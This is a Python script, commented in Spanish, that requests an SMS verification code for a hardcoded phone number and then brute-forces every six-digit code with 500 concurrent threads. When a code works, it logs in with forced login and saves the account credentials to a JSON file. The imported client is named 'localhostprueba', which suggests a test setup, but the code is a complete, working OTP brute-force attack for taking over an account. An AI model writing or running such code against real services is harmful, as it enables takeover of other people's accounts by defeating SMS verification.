import asyncio
import uuid
import threading
from concurrent.futures import ThreadPoolExecutor
from localhostprueba import AuthClient

PHONE   = "53073496"
TOTAL   = 1_000_000
BATCH   = 5000          # códigos por tanda (como pediste)
WORKERS = 500           # hilos reales en el executor (I/O bound)

auth = AuthClient()
CT   = str(uuid.uuid4())


async def main():
    loop = asyncio.get_running_loop()
    executor = ThreadPoolExecutor(max_workers=WORKERS)

    print("Solicitando SMS...", flush=True)
    await loop.run_in_executor(executor, lambda: auth.reserve(PHONE, client_token=CT))
    print(f"SMS solicitado. Brute force 000000 → 999999 con {WORKERS} hilos...", flush=True)

    stop = threading.Event()
    sem  = asyncio.Semaphore(WORKERS)
    resultado = None
    lock = threading.Lock()

    def intentar_sync(code: str):
        if stop.is_set():
            return None
        try:
            creds = auth.register(PHONE, code, client_token=CT)
            if creds and creds.passwd:
                with lock:
                    if not stop.is_set():
                        stop.set()
                        return code, creds
            return None
        except Exception:
            return None

    async def intentar(code: str):
        nonlocal resultado
        if stop.is_set():
            return
        async with sem:
            if stop.is_set():
                return
            res = await loop.run_in_executor(executor, intentar_sync, code)
            if res and resultado is None:
                resultado = res
                stop.set()

    for inicio in range(0, TOTAL, BATCH):
        if stop.is_set():
            break
        fin   = min(inicio + BATCH, TOTAL)
        codes = [f"{i:06d}" for i in range(inicio, fin)]
        print(f"🔍 {codes[0]} ... {codes[-1]}", flush=True)

        tareas = [asyncio.create_task(intentar(c)) for c in codes]
        # Espera la tanda completa; stop cancela las pendientes
        for t in asyncio.as_completed(tareas):
            await t
            if stop.is_set():
                for tt in tareas:
                    if not tt.done():
                        tt.cancel()
                break
        await asyncio.gather(*tareas, return_exceptions=True)

    executor.shutdown(wait=False)
    return resultado


if __name__ == "__main__":
    resultado = asyncio.run(main())

    if resultado:
        code, creds = resultado
        print(f"✅ Código adivinado: {code}", flush=True)
        auth.login(creds, force=True)
        creds.save("credenciales.json")
        print("Listo. Guardado en credenciales.json")
        print("Usuario:", creds.username)
    else:
        print("❌ No se encontró código válido en 000000-999999")
